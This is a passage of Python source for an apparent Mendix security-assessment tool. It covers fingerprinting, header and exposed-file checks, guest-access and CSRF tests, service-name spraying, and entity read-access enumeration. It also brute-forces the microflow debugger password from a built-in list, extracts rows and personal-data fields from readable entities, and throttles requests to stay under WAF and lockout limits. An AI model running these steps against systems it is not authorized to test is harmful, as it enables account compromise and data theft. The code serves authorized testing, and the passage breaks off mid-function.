"""
MendixScope — recon engine
===========================
Authorized recon for Mendix runtimes: fingerprinting, security-header and
handler mapping, anonymous-access detection, entity read-access enumeration,
published-service discovery, callable-microflow intelligence and live
microflow / data-extraction primitives used by the web UI.

MendixScope — a ReactiveZero security tool.
Copyright (c) 2026 ReactiveZero (https://reactivezero.com). MIT License.

Use ONLY against Mendix apps you own or are explicitly authorized to test.
"""
from __future__ import annotations

import asyncio
import base64
import json
import re
from typing import Any

import httpx

# --------------------------------------------------------------------------- #
#  Static probe lists (mirrors the bash tool)
# --------------------------------------------------------------------------- #
HANDLER_PATHS = [
    "/xas/", "/file", "/link/", "/p/", "/rest/", "/odata/", "/ws/", "/ws-doc/",
    "/api/", "/api-doc/", "/rest-doc/", "/odata-doc/", "/debugger/", "/_debug/",
    "/monitoring/", "/flags", "/health",
]
ASSET_PATHS = [
    "/index.html", "/login.html", "/index.js", "/manifest.webmanifest",
    "/service-worker.js", "/robots.txt", "/offline.html",
    "/unsupported-browser.html", "/components.json",
    "/login-with-mendixsso-button.html", "/login-with-mendixsso-automatically.html",
]
LEAK_PATHS = [
    "/theme.compiled.css.map", "/dist/index.js.map", "/model/",
    "/model/metadata.json", "/model/config.json", "/web.config", "/.classpath",
    "/.project", "/m2ee.yaml", "/Settings.yaml", "/.git/config", "/.git/HEAD",
    "/database/", "/data/", "/deployment/", "/META-INF/MANIFEST.MF",
    "/WEB-INF/web.xml", "/log/", "/modeler-merge-marker", "/processedfiles.json",
]
DIR_PATHS = ["/pages/", "/widgets/", "/nanoflows/", "/resources/", "/js/", "/css/"]
SEC_HEADERS = [
    "Content-Security-Policy", "X-Frame-Options", "X-Content-Type-Options",
    "Strict-Transport-Security", "Referrer-Policy", "Permissions-Policy", "Set-Cookie",
]
DEFAULT_ENTITIES = [
    "System.User", "Administration.Account", "System.UserRole", "System.Session",
    "System.FileDocument", "System.Image", "System.Language", "System.TimeZone",
]
DEBUGGER_PWDS = [
    "", "1", "debug", "debugger", "Debugger1", "admin", "admin123", "password",
    "Password1", "mendix", "Mendix1", "Mendix123", "test", "changeme", "secret",
    "debugpass", "P@ssw0rd", "welcome", "demo", "root", "debug123", "letmein",
]
COMMON_SVC = (
    "MyFirstModule Administration WebActions ObjectHandling CommunityCommons "
    "RestServices ODataService Deeplink DeepLink NativeMobileResources Atlas_Core "
    "WebService WebService1 Service Service1 IntegrationService ExportService ImportService "
    "DataService PublicService ExternalService PublishService SyncService NotificationService "
    "CustomerService OrderService UserService AccountService BookingService "
    "InvoiceService PaymentService DocumentService EmailService SchedulerService "
    "TaskService AdminService PortalService Appointment Customer Booking"
).split()
DEEPLINK_NAMES = (
    "home login account profile dashboard admin reset resetpassword changepassword "
    "verify confirm activate unsubscribe appointment booking schedule"
).split()

UA = "MendixScope/1.0 (authorized-recon)"
ENTITY_RE = re.compile(r"^[A-Za-z0-9_]+\.[A-Za-z0-9_]+$")
PII_RE = re.compile(
    r"naam|mail|tele|phone|postcode|adres|street|city|kenteken|code|user|pass|name|email|id",
    re.I,
)
# attribute-name preferences for turning an object into a human-readable GUID label
LABEL_ATTR_PRIORITY = [
    "name", "title", "fullname", "displayname", "label", "description", "subject",
    "caption", "reference", "number", "code", "email", "username", "login",
]


class Throttle:
    """Shared min-interval limiter installed as an httpx request event-hook.

    Spaces the *start* of every request through the clients it is attached to by
    at least `delay` seconds — a global rate limit to stay under WAF/lockout
    thresholds during authorized testing. delay<=0 is a no-op.
    """

    def __init__(self, delay: float = 0.0):
        try:
            self.delay = max(0.0, float(delay or 0))
        except (TypeError, ValueError):
            self.delay = 0.0
        self._lock = asyncio.Lock()
        self._next = 0.0

    async def __call__(self, request):  # httpx async request hook
        if self.delay <= 0:
            return
        async with self._lock:
            loop = asyncio.get_event_loop()
            wait = self._next - loop.time()
            if wait > 0:
                await asyncio.sleep(wait)
            self._next = loop.time() + self.delay


def _auth_headers(cookie: str | None = None, headers: dict | None = None) -> dict:
    """Base client headers: UA + optional custom headers + optional raw Cookie.

    `headers` lets an operator attach Authorization / custom auth-proxy headers;
    `cookie` attaches a pre-authenticated session cookie so a target behind SSO
    can be assessed without a username/password login.
    """
    h = {"User-Agent": UA}
    for k, v in (headers or {}).items():
        if k and v is not None and str(k).lower() != "user-agent":
            h[str(k)] = str(v)
    if cookie and str(cookie).strip():
        h["Cookie"] = str(cookie).strip()
    return h


def make_client(proxy=None, base_headers=None, throttle: Throttle | None = None,
                timeout: float = 12) -> httpx.AsyncClient:
    hooks = {"request": [throttle]} if (throttle and throttle.delay > 0) else None
    return httpx.AsyncClient(verify=False, timeout=timeout, follow_redirects=False,
                             headers=base_headers or {"User-Agent": UA}, proxy=proxy,
                             event_hooks=hooks)


def _is_session_error(status: int, body) -> bool:
    """True when a live /xas/ response signals an expired / invalid session.

    Mendix answers a lapsed session with 401, or a runtime exception whose text
    mentions the session/login. Used to trigger a single transparent re-login.
    """
    if status == 401:
        return True
    blob = ""
    if isinstance(body, dict):
        blob = json.dumps(body).lower()
    elif isinstance(body, str):
        blob = body.lower()
    if "session" in blob and any(w in blob for w in ("invalid", "expired", "no longer", "not logged", "login")):
        return True
    return False


def _pick_label(attrs: dict) -> str:
    """Best human-readable one-liner for an object, for GUID-suggestion menus."""
    low = [(k, k.lower(), v) for k, v in (attrs or {}).items()]
    for want in LABEL_ATTR_PRIORITY:
        for k, lk, v in low:
            if want in lk and v not in (None, "", []):
                return f"{k}={v}"
    for k, lk, v in low:  # any populated scalar
        if isinstance(v, (str, int, float)) and str(v).strip():
            return f"{k}={v}"
    return ""


def _svc_transforms(name: str) -> list[str]:
    """Widen a module/service name into plausible published-service variants."""
    out = [name]
    out.append(re.sub(r"V[0-9]+$", "", name))
    out.append(re.sub(r"(Web)?[Ss]ervices?V?[0-9]*$", "", name))
    out.append(re.sub(r"(WS|API|Api|Soap|SOAP)V?[0-9]*$", "", name))
    out.append(re.sub(r"_?Ext$", "", name))
    return [o for o in out if o]


class MendixRecon:
    """Streaming recon engine. `run()` is an async generator of event dicts."""

    def __init__(self, base_url: str, username: str | None = None,
                 password: str | None = None, options: dict | None = None):
        self.base = base_url.rstrip("/")
        self.user = username or None
        self.pw = password or ""
        opt = options or {}
        self.rows = int(opt.get("rows", 5))
        self.do_extract = bool(opt.get("extract", True))
        self.do_services = bool(opt.get("services", True))
        self.do_debugger = bool(opt.get("debugger", True))
        self.extra_services = (opt.get("extra_services") or "").split()
        self.extra_entities = (opt.get("extra_entities") or "").split()
        self.proxy = opt.get("proxy") or None
        self.cookie = opt.get("cookie") or None
        self.custom_headers = opt.get("headers") or None
        self.extra_headers = _auth_headers(self.cookie, self.custom_headers)
        self.throttle = Throttle(opt.get("delay") or 0)
        # authenticated either by credentials OR by a supplied cookie / auth header
        self.has_auth = bool(self.user or self.cookie or self.custom_headers)

        # accumulated structured result (persisted)
        self.result: dict[str, Any] = {
            "target": self.base, "auth": self.user or "none",
            "fingerprint": {}, "headers": {}, "handlers": [], "files": [],
            "guest": {}, "services": {"transports": [], "hits": [], "wsdl": [], "odata_meta": []},
            "entities": [], "microflows": {"guest": None, "auth": None},
            "deeplinks": [], "debugger": {}, "findings": [],
            "modules": [], "discovered_entities": [], "bootstrap": {},
        }
        self.findings: list[dict] = []
        self.modules: set[str] = set()
        self.discovered_entities: set[str] = set()
        self.guest_boot: dict | None = None
        self.auth_boot: dict | None = None
        self.guest_enabled = False

    # ----------------------------- event helpers ---------------------------- #
    def ev(self, level: str, msg: str, section: str | None = None, **extra) -> dict:
        return {"type": "log", "level": level, "section": section, "msg": msg, **extra}

    def finding(self, severity: str, title: str, detail: str = "", section: str | None = None) -> dict:
        f = {"severity": severity, "title": title, "detail": detail, "section": section}
        self.findings.append(f)
        self.result["findings"] = self.findings
        return {"type": "finding", **f}

    def patch(self, key: str, value: Any) -> dict:
        self.result[key] = value
        return {"type": "result", "key": key, "value": value}

    # ----------------------------- HTTP helpers ----------------------------- #
    def _client(self, timeout: float = 12) -> httpx.AsyncClient:
        """A client carrying this engine's proxy, auth headers/cookie and throttle."""
        return make_client(self.proxy, dict(self.extra_headers), self.throttle, timeout)

    async def _code(self, client: httpx.AsyncClient, path: str, method="GET", **kw) -> int:
        try:
            r = await client.request(method, self.base + path, **kw)
            return r.status_code
        except Exception:
            return 0

    async def _xas(self, client: httpx.AsyncClient, action: dict, csrf="0", cookies=None) -> httpx.Response | None:
        try:
            return await client.post(
                self.base + "/xas/", json=action,
                headers={"Content-Type": "application/json", "X-Csrf-Token": csrf},
                cookies=cookies,
            )
        except Exception:
            return None

    # ----------------------------- model mining ----------------------------- #
    def _harvest(self, boot: dict):
        """Mine modules + entities from a bootstrap (objectType, klass, microflows)."""
        def walk_klass(o):
            if isinstance(o, dict):
                for k, v in o.items():
                    if k == "klass" and isinstance(v, str):
                        yield v
                    yield from walk_klass(v)
            elif isinstance(o, list):
                for v in o:
                    yield from walk_klass(v)

        ents = set()
        for m in boot.get("metadata", []) or []:
            ot = m.get("objectType")
            if ot and ENTITY_RE.match(ot):
                ents.add(ot)
        for kl in walk_klass(boot):
            if ENTITY_RE.match(kl):
                ents.add(kl)
        # microflow-referenced entities (a[][1] ctx + p[])
        for key in (boot.get("microflows") or {}):
            try:
                d = json.loads(key)
            except Exception:
                continue
            for pair in (d.get("a") or []):
                if isinstance(pair, list) and len(pair) > 1 and ENTITY_RE.match(str(pair[1])):
                    ents.add(pair[1])
            for p in (d.get("p") or []):
                if ENTITY_RE.match(str(p)):
                    ents.add(p)
        self.discovered_entities |= ents
        for e in ents:
            self.modules.add(e.split(".")[0])
        # modules from constants + enumerations
        for c in boot.get("constants", []) or []:
            n = c.get("name", "")
            if "." in n:
                self.modules.add(n.split(".")[0])
        for en in (boot.get("enumerations") or {}):
            if "." in en:
                self.modules.add(en.split(".")[0])

    def _entity_list(self) -> list[str]:
        seen, out = set(), []
        for e in DEFAULT_ENTITIES + sorted(self.discovered_entities) + self.extra_entities:
            if e and e not in seen:
                seen.add(e); out.append(e)
        return out

    def _svc_candidates(self) -> list[str]:
        mods = sorted(self.modules)
        ordered = [m for m in mods if re.search(r"service|api|soap|rest|odata|integration|external|export|import|webservice|ws", m, re.I)]
        ordered += [m for m in mods if m not in ordered]
        ordered += self.extra_services + COMMON_SVC
        seen, out = set(), []
        for name in ordered:
            for v in _svc_transforms(name):
                if v and v.lower() != "system" and v not in seen:
                    seen.add(v); out.append(v)
        return out

    @staticmethod
    def _attrs_schema(boot: dict, entity: str) -> dict:
        for m in boot.get("metadata", []) or []:
            if m.get("objectType") == entity:
                attrs = {}
                for k, v in (m.get("attributes") or {}).items():
                    if v.get("type") not in ("ObjectReference", "ObjectReferenceSet", "Binary"):
                        attrs[k] = {}
                return attrs
        return {}

    # =========================== main run loop ============================== #
    async def run(self):
        yield {"type": "start", "target": self.base, "auth": self.user or "none"}
        async with self._client() as client:
            async for e in self.s1_fingerprint(client): yield e
            async for e in self.s2_headers(client): yield e
            async for e in self.s3_handlers(client): yield e
            async for e in self.s4_files(client): yield e
            async for e in self.s5_guest(client): yield e
            async for e in self.s6_unauth(client): yield e
            if self.has_auth:
                async for e in self.s7_auth(client): yield e
            if self.do_services:
                async for e in self.s8_services(client): yield e
            async for e in self.s9_entities(client): yield e
            async for e in self.s11_microflows(client): yield e
            if self.do_debugger:
                async for e in self.s10_debugger(client): yield e

        self.result["modules"] = sorted(self.modules)
        self.result["discovered_entities"] = sorted(self.discovered_entities)
        sev_order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
        self.findings.sort(key=lambda f: sev_order.get(f["severity"], 9))
        self.result["findings"] = self.findings
        yield {"type": "done", "result": self.result, "findings": self.findings}

    # ------------------------------- sections ------------------------------- #
    async def s1_fingerprint(self, client):
        yield self.ev("section", "1. Reachability & fingerprint", section="fingerprint")
        try:
            root = await client.get(self.base + "/")
        except Exception as ex:
            yield self.finding("info", "Target unreachable", str(ex), "fingerprint")
            return
        body = root.text
        is_mx = bool(re.search(r"dist/index\.js|mxclientsystem|<title>Mendix", body, re.I))
        try:
            xr = await client.get(self.base + "/xas/")
            if xr.status_code == 401 or "XASSESSIONID" in xr.headers.get("set-cookie", ""):
                is_mx = True
            xas_code = xr.status_code
        except Exception:
            xas_code = 0
        fp = {"root_code": root.status_code, "xas_code": xas_code, "is_mendix": is_mx,
              "server": root.headers.get("server", "")}
        yield self.patch("fingerprint", fp)
        yield self.ev("info", f"GET / -> {root.status_code}; GET /xas/ -> {xas_code}", "fingerprint")
        if is_mx:
            yield self.ev("ok", "Looks like a Mendix app (xas/ + client bundle present)", "fingerprint")
        else:
            yield self.ev("warn", "Did not positively fingerprint Mendix — continuing anyway", "fingerprint")

    async def s2_headers(self, client):
        yield self.ev("section", "2. Security headers", section="headers")
        out = {}
        for path in ("/", "/login.html"):
            try:
                r = await client.get(self.base + path)
            except Exception:
                continue
            present = {h: r.headers.get(h) for h in SEC_HEADERS if r.headers.get(h)}
            missing = [h for h in SEC_HEADERS if not r.headers.get(h)]
            out[path] = {"present": present, "missing": missing}
            if "Content-Security-Policy" not in present:
                yield self.finding("medium", f"No Content-Security-Policy on {path}", "", "headers")
            if "X-Content-Type-Options" not in present:
                yield self.finding("low", f"No X-Content-Type-Options on {path}", "", "headers")
            if "X-Frame-Options" not in present:
                yield self.ev("warn", f"No X-Frame-Options on {path} (clickjacking)", "headers")
        yield self.patch("headers", out)

    async def s3_handlers(self, client):
        yield self.ev("section", "3. Runtime request-handler map", section="handlers")
        rows = []
        codes = await asyncio.gather(*[self._code(client, p) for p in HANDLER_PATHS])
        for p, c in zip(HANDLER_PATHS, codes):
            state = "not mounted" if c == 404 else ("no response" if c == 0 else "present")
            rows.append({"path": p, "code": c, "state": state})
        yield self.patch("handlers", rows)
        for r in rows:
            yield self.ev("info", f"{r['code']:>4}  {r['path']}  ({r['state']})", "handlers")
        if any(r["path"] == "/debugger/" and r["code"] == 401 for r in rows):
            yield self.ev("warn", "/debugger/ mounted — ensure disabled in prod w/ strong password", "handlers")

    async def s4_files(self, client):
        yield self.ev("section", "4. Exposed / interesting file scan", section="files")
        out = []
        codes = await asyncio.gather(*[self._code(client, p) for p in LEAK_PATHS])
        for p, c in zip(LEAK_PATHS, codes):
            out.append({"path": p, "code": c})
            if c == 200:
                if p.endswith(".map"):
                    yield self.finding("medium", f"Source map exposed: {p}", "leaks original source", "files")
                else:
                    yield self.finding("medium", f"Sensitive path served: {p}", "", "files")
        # dir listings
        for p in DIR_PATHS:
            c = await self._code(client, p)
            if c == 200:
                try:
                    t = (await client.get(self.base + p)).text
                    if re.search(r"index of|<a href=", t, re.I):
                        yield self.finding("low", f"Directory listing enabled: {p}", "", "files")
                except Exception:
                    pass
        yield self.patch("files", out)

    async def s5_guest(self, client):
        yield self.ev("section", "5. Guest / anonymous access (roles[] in bootstrap)", section="guest")
        gc = self._client()
        try:
            r = await self._xas(gc, {"action": "get_session_data", "params": {"preferredLanguages": ["en_US"]}})
            if r is None:
                yield self.ev("warn", "no response to get_session_data", "guest"); return
            try:
                boot = r.json()
            except Exception:
                boot = {}
            self.guest_boot = boot
            self.guest_csrf = boot.get("csrftoken", "")
            self.guest_cookies = dict(gc.cookies)
            self._harvest(boot)
            roles = boot.get("roles") or []
            is_anon = bool(((boot.get("user") or {}).get("attributes") or {}).get("IsAnonymous", {}).get("value"))
            env = ",".join(c.get("value", "") for c in (boot.get("constants") or [])
                           if re.search("environment", c.get("name", ""), re.I))
            app = ((boot.get("uiconfig") or {}).get("profile") or {}).get("title", "")
            demo = boot.get("demoUsers")
            guest = {"roles": roles, "is_anonymous": is_anon, "environment": env,
                     "app": app, "demoUsers": demo, "csrftoken": boot.get("csrftoken", "")}
            # corroborating data probe
            rc = 401
            if self.guest_cookies:
                rc = await self._code(gc, "/xas/", "POST",
                                      json={"action": "retrieve_by_xpath",
                                            "params": {"xpath": "//System.User",
                                                       "schema": {"offset": 0, "amount": 1, "sort": [], "attributes": {}}}},
                                      headers={"Content-Type": "application/json", "X-Csrf-Token": self.guest_csrf})
            guest["user_retrieve_code"] = rc
            self.result["bootstrap"]["guest_constants"] = boot.get("constants", [])
            yield self.patch("guest", guest)
            if roles:
                self.guest_enabled = True
                yield self.finding("high", f"Guest login ENABLED — anonymous role(s): {', '.join(roles)}",
                                   f"IsAnonymous={is_anon}; map this role's reach", "guest")
                if env and re.search("prod", env, re.I):
                    yield self.ev("warn", f"environment constant = {env} (PRODUCTION) — confirm scope", "guest")
            elif rc != 401 or (isinstance(demo, list) and demo):
                self.guest_enabled = True
                yield self.finding("high", f"Anonymous access ENABLED (retrieve -> {rc})", "", "guest")
            else:
                yield self.ev("ok", "Anonymous access disabled (no app roles; retrieve -> 401)", "guest")
        finally:
            await gc.aclose()

    async def s6_unauth(self, client):
        yield self.ev("section", "6. Unauthenticated /xas/ data action (must be 401)", section="guest")
        c = await self._code(client, "/xas/", "POST",
                             json={"action": "retrieve_by_xpath",
                                   "params": {"xpath": "//System.User",
                                              "schema": {"offset": 0, "amount": 1, "sort": [], "attributes": {}}}},
                             headers={"Content-Type": "application/json"})
        if c == 401:
            yield self.ev("ok", "unauth retrieve_by_xpath -> 401 (enforced)", "guest")
        else:
            yield self.finding("high", f"unauth retrieve_by_xpath -> {c} (expected 401!)", "", "guest")

    async def s7_auth(self, client):
        who = self.user or ("cookie/header" if (self.cookie or self.custom_headers) else "none")
        yield self.ev("section", f"7. Authenticated session & CSRF tests (auth={who})", section="auth")
        sess = await self._auth_session()
        if not sess:
            yield self.finding("info", "Auth failed — skipping authenticated tests "
                               "(bad credentials / expired cookie?)", "", "auth"); return
        cookies, csrf, boot = sess
        self.auth_boot = boot
        self.auth_csrf = csrf
        self.auth_cookies = cookies
        self._harvest(boot)
        yield self.ev("ok", f"auth -> 200 ; roles={boot.get('roles')}", "auth")
        # CSRF matrix
        act = {"action": "retrieve_by_xpath",
               "params": {"xpath": "//System.User", "schema": {"offset": 0, "amount": 1, "sort": [], "attributes": {}}}}
        c_no = await self._code(client, "/xas/", "POST", json=act, cookies=cookies,
                                headers={"Content-Type": "application/json"})
        c_hd = await self._code(client, "/xas/", "POST", json=act, cookies=cookies,
                                headers={"Content-Type": "application/json", "X-Csrf-Token": csrf})
        if c_no == 401:
            yield self.ev("ok", "no CSRF token -> 401 (enforced)", "auth")
        else:
            yield self.finding("high", f"CSRF not enforced (no token -> {c_no})", "", "auth")
        yield self.ev("info", f"valid token -> {c_hd}", "auth")

    async def s8_services(self, client):
        yield self.ev("section", "8. Published services (REST / OData / SOAP)", section="services")
        bases = {}
        for t in ("rest", "odata", "ws"):
            bases[t] = await self._code(client, f"/{t}/")
        transports = [{"transport": t, "base": f"/{t}/", "code": c,
                       "state": "not mounted" if c == 404 else "mounted"} for t, c in bases.items()]
        self.result["services"]["transports"] = transports
        yield self.patch("services", self.result["services"])
        for tr in transports:
            yield self.ev("info" if tr["code"] != 404 else "dim",
                          f"{tr['transport']:<6} {tr['base']:<8} {tr['code']} {tr['state']}", "services")
        # doc UIs
        for d in ("/rest-doc/", "/odata-doc/", "/ws-doc/"):
            c = await self._code(client, d)
            if c == 200:
                yield self.finding("medium", f"service doc UI exposed unauth: {d}", "", "services")
            elif c in (401, 403):
                yield self.ev("info", f"doc UI {d} -> {c} (present, needs auth)", "services")
        # SOAP base fault oracle
        if bases["ws"] != 404:
            try:
                wf = await client.post(self.base + "/ws/", content="<x/>",
                                       headers={"Content-Type": "text/xml"})
                m = re.search(r"<faultstring>([^<]*)</faultstring>", wf.text, re.I)
                if m:
                    yield self.ev("info", f"SOAP /ws/ fault: \"{m.group(1)}\" => /ws/<Service>?wsdl", "services")
            except Exception:
                pass
        if all(b == 404 for b in bases.values()):
            yield self.ev("ok", "no REST/OData/SOAP transports mounted", "services")
            return
        cands = self._svc_candidates()
        yield self.ev("info", f"spraying {len(cands)} service-name candidate(s) [model + transforms + defaults]", "services")
        sem = asyncio.Semaphore(12)
        hits, wsdls, odata_meta = [], [], []

        async def probe(name):
            async with sem:
                # OData
                if bases["odata"] != 404:
                    for v in ("v1", "v2", ""):
                        p = f"/odata/{name}" + (f"/{v}" if v else "")
                        c = await self._code(client, p + "/")
                        if c in (200, 401):
                            mc = await self._code(client, p + "/$metadata")
                            hit = {"transport": "odata", "url": p + "/", "code": c,
                                   "metadata": mc == 200}
                            hits.append(hit)
                            if c == 200:
                                self.finding("high", f"OData readable unauth: {p}/", "", "services")
                            if mc == 200:
                                odata_meta.append(self.base + p + "/$metadata")
                                self.finding("medium", f"OData $metadata readable: {p}/$metadata", "data-model disclosure", "services")
                # REST
                if bases["rest"] != 404:
                    for v in ("v1", "v2", ""):
                        p = f"/rest/{name}" + (f"/{v}" if v else "")
                        c = await self._code(client, p + "/")
                        if c != 404:
                            hits.append({"transport": "rest", "url": p + "/", "code": c, "metadata": False})
                # SOAP — body-aware
                if bases["ws"] != 404:
                    try:
                        wb = (await client.get(self.base + f"/ws/{name}?wsdl")).text
                    except Exception:
                        wb = ""
                    if re.search(r"<(wsdl:)?definitions|targetNamespace=", wb, re.I):
                        ops = sorted(set(re.findall(r"<(?:wsdl:)?operation name=\"([^\"]+)\"", wb)))
                        typ = sorted(set(re.findall(r"<(?:xsd:|xs:)?(?:complexType|element) name=\"([^\"]+)\"", wb)))
                        wsdls.append({"name": name, "url": f"/ws/{name}?wsdl", "operations": ops, "types": typ[:60], "wsdl": wb})
                        self.finding("high", f"SOAP service exists, WSDL readable: /ws/{name}?wsdl",
                                     f"operations: {', '.join(ops[:8])}", "services")

        await asyncio.gather(*[probe(n) for n in cands])
        self.result["services"]["hits"] = hits
        self.result["services"]["wsdl"] = wsdls
        self.result["services"]["odata_meta"] = odata_meta
        yield self.patch("services", self.result["services"])
        for h in hits:
            yield self.ev("flag", f"{h['transport']} {h['url']} -> {h['code']}" + (" [$metadata]" if h.get("metadata") else ""), "services")
        for w in wsdls:
            yield self.ev("flag", f"WSDL /ws/{w['name']} ops={len(w['operations'])} types={len(w['types'])}", "services")
        # chain OData metadata -> entity sets
        for m in odata_meta:
            try:
                t = (await client.get(m)).text
                sets = sorted(set(re.findall(r"EntitySet Name=\"([^\"]+)\"", t)))
                if sets:
                    self.discovered_entities |= set(sets)
                    yield self.ev("info", f"OData $metadata sets: {', '.join(sets[:12])}", "services")
            except Exception:
                pass
        if bases["ws"] != 404 and not wsdls:
            yield self.ev("info", "WS up but no candidate matched — try /ws-doc/ (auth) or extra_services", "services")

    async def s9_entities(self, client):
        yield self.ev("section", "9. Authorization / entity read-access", section="entities")
        # pick the strongest available session for reads
        if getattr(self, "auth_cookies", None):
            cookies, csrf, boot = self.auth_cookies, self.auth_csrf, self.auth_boot
            label = f"user '{self.user}'" if self.user else "cookie/header auth"
        elif self.guest_enabled and getattr(self, "guest_cookies", None):
            cookies, csrf, boot, label = self.guest_cookies, self.guest_csrf, self.guest_boot, "guest/anonymous"
        else:
            yield self.ev("ok", "no readable session (anonymous disabled, no creds) — skipping", "entities")
            return
        yield self.ev("info", f"enumerating read access as {label}", "entities")
        rows, readable = [], []
        for e in self._entity_list():
            cnt = await self._xcount(client, e, cookies, csrf)
            access = "denied"
            if cnt == "ERR":
                access = "denied"
            elif cnt == 0:
                access = "empty"
            else:
                access = f"READ({cnt})"
                readable.append(e)
                if e in ("System.User", "Administration.Account", "System.FileDocument", "System.Session") and not self.has_auth:
                    access = f"OVER-BROAD({cnt})"
                    yield self.finding("high", f"guest can read {e} ({cnt} objects)", "over-broad entity access rule", "entities")
            rows.append({"entity": e, "count": cnt, "access": access})
        yield self.patch("entities", rows)
        for r in rows:
            lvl = "flag" if r["access"].startswith(("READ", "OVER")) else "dim"
            yield self.ev(lvl, f"{r['entity']:<40} {r['count']}  {r['access']}", "entities")
        # extraction
        if self.do_extract and readable:
            yield self.ev("info", f"extracting up to {self.rows} row(s) for {len(readable)} readable entit(y/ies)…", "entities")
            ext = []
            for e in readable:
                data = await self._extract(client, e, boot, cookies, csrf)
                if data:
                    ext.append({"entity": e, "rows": data})
                    yield self.ev("ok", f"{e}: {len(data)} row(s) extracted", "entities")
            self.result["extracted"] = ext
            yield self.patch("extracted", ext)
        # deeplinks
        async for ev in self._deeplinks(client, cookies, csrf, label):
            yield ev

    async def s10_debugger(self, client):
        yield self.ev("section", "10. Microflow debugger (/debugger/)", section="debugger")
        c = await self._code(client, "/debugger/", "POST", json={}, headers={"Content-Type": "application/json"})
        if c == 404:
            yield self.ev("ok", "/debugger/ not mounted", "debugger")
            yield self.patch("debugger", {"enabled": False})
            return
        yield self.finding("high", f"/debugger/ ENABLED (POST -> {c})",
                           "if password weak: read vars, set breakpoints, EXECUTE microflows, session takeover", "debugger")
        found = None
        for pw in DEBUGGER_PWDS:
            import base64
            b = base64.b64encode(pw.encode()).decode()
            cc = await self._code(client, "/debugger/", "POST", json={},
                                  headers={"Content-Type": "application/json", "X-Debugger-Authentication": b})
            if cc != 401:
                found = pw; break
        if found is not None:
            yield self.finding("critical", f"DEBUGGER PASSWORD RECOVERED: '{found}'", "full app compromise", "debugger")
            yield self.patch("debugger", {"enabled": True, "password": found})
        else:
            yield self.ev("ok", "no weak debugger password found via built-in list", "debugger")
            yield self.patch("debugger", {"enabled": True, "password": None})

    async def s11_microflows(self, client):
        yield self.ev("section", "11. Callable microflow intelligence", section="microflows")
        for label, boot in (("guest", self.guest_boot), ("auth", self.auth_boot)):
            if not boot:
                continue
            mf = boot.get("microflows") or {}
            if not mf:
                continue
            groups, parameterless = [], []
            assocs = set()
            for key, val in mf.items():
                try:
                    d = json.loads(key)
                except Exception:
                    continue
                p = d.get("p") or []
                a = d.get("a") or []
                hashes = [h for h in str(val).split(",") if h]
                groups.append({"params": p, "hashes": hashes})
                if not p and not a:
                    parameterless += hashes
                for pair in a:
                    if isinstance(pair, list) and pair and "_" in str(pair[0]):
                        assocs.add(pair[0])
            data = {"total": len(groups), "groups": groups,
                    "parameterless": parameterless, "associations": sorted(assocs)}
            self.result["microflows"][label] = data
            yield self.patch("microflows", self.result["microflows"])
            yield self.ev("info", f"{label}: {len(groups)} microflow group(s) invocable; "
                                  f"{len(parameterless)} parameterless hash(es); {len(assocs)} association(s)", "microflows")
            if parameterless:
                yield self.finding("high",
                                   f"{label}: {len(parameterless)} PARAMETERLESS microflow(s) directly invocable",
                                   "test for unauthenticated logic execution (use the Microflows tab)", "microflows")

    # ----------------------- read / extraction helpers ---------------------- #
    async def _xcount(self, client, entity, cookies, csrf):
        try:
            resp = await client.post(self.base + "/xas/",
                                     json={"action": "retrieve_by_xpath",
                                           "params": {"xpath": f"//{entity}", "schema": {}, "count": True}},
                                     headers={"Content-Type": "application/json", "X-Csrf-Token": csrf},
                                     cookies=cookies)
            j = resp.json()
            if "count" in j:
                return j["count"]
            return "ERR"
        except Exception:
            return "ERR"

    async def _extract(self, client, entity, boot, cookies, csrf):
        schema_attrs = self._attrs_schema(boot or {}, entity)
        try:
            resp = await client.post(self.base + "/xas/",
                                     json={"action": "retrieve_by_xpath",
                                           "params": {"xpath": f"//{entity}",
                                                      "schema": {"offset": 0, "amount": self.rows,
                                                                 "sort": [], "attributes": schema_attrs}}},
                                     headers={"Content-Type": "application/json", "X-Csrf-Token": csrf},
                                     cookies=cookies)
            j = resp.json()
            out = []
            for o in (j.get("objects") or []):
                row = {"guid": o.get("guid")}
                for k, v in (o.get("attributes") or {}).items():
                    row[k] = v.get("value")
                out.append(row)
            return out
        except Exception:
            return []

    async def _deeplinks(self, client, cookies, csrf, label):
        try:
            resp = await client.post(self.base + "/xas/",
                                     json={"action": "retrieve_by_xpath",
                                           "params": {"xpath": "//DeepLink.DeepLink",
                                                      "schema": {"offset": 0, "amount": 500, "sort": [],
                                                                 "attributes": {"Name": {}, "Microflow": {}, "IndexPage": {},
                                                                                "AllowGuests": {}, "UseStringArgument": {}, "ObjectType": {}}}}},
                                     headers={"Content-Type": "application/json", "X-Csrf-Token": csrf},
                                     cookies=cookies)
            j = resp.json()
            dls = []
            for o in (j.get("objects") or []):
                a = o.get("attributes") or {}
                dl = {"name": (a.get("Name") or {}).get("value"),
                      "allow_guests": (a.get("AllowGuests") or {}).get("value"),
                      "microflow": (a.get("Microflow") or {}).get("value"),
                      "index_page": (a.get("IndexPage") or {}).get("value")}
                dls.append(dl)
                if dl["allow_guests"]:
                    yield self.finding("medium", f"deeplink /link/{dl['name']} AllowGuests=true",
                                       "anonymous entry point", "deeplinks")
            names = [d["name"] for d in dls if d["name"]] or DEEPLINK_NAMES
            for nm in names:
                code = await self._code(client, f"/link/{nm}", cookies=cookies)
                for d in dls:
                    if d["name"] == nm:
                        d["code"] = code
            if not [d for d in dls if d.get("name")]:
                # wordlist fallback probe results
                dls = [{"name": nm, "code": await self._code(client, f"/link/{nm}", cookies=cookies)} for nm in DEEPLINK_NAMES]
            self.result["deeplinks"] = dls
            yield self.patch("deeplinks", dls)
            yield self.ev("info", f"{label}: {len(dls)} deeplink(s) enumerated", "deeplinks")
        except Exception as ex:
            yield self.ev("warn", f"deeplink enum failed: {ex}", "deeplinks")

    # ------------------------- live session primitives ---------------------- #
    async def _auth_session(self):
        """Best authenticated session for the engine's configured auth, or None.

        Credentials -> login; else a supplied cookie / auth header -> use as-is;
        callers fall back to guest_session() when this returns None.
        """
        if self.user:
            s = await self.establish_session(self.user, self.pw)
            if s:
                return s
        if self.cookie or self.custom_headers:
            return await self.header_session()
        return None

    async def establish_session(self, user, pw):
        """Return (cookies_dict, csrf, bootstrap_json) for a logged-in session, or None."""
        c = self._client()
        try:
            lb = await self._xas(c, {"action": "login", "params": {"username": user, "password": pw}})
            if lb is None or '"csrftoken"' not in lb.text:
                return None
            csrf = lb.json().get("csrftoken", "")
            gb = await c.post(self.base + "/xas/",
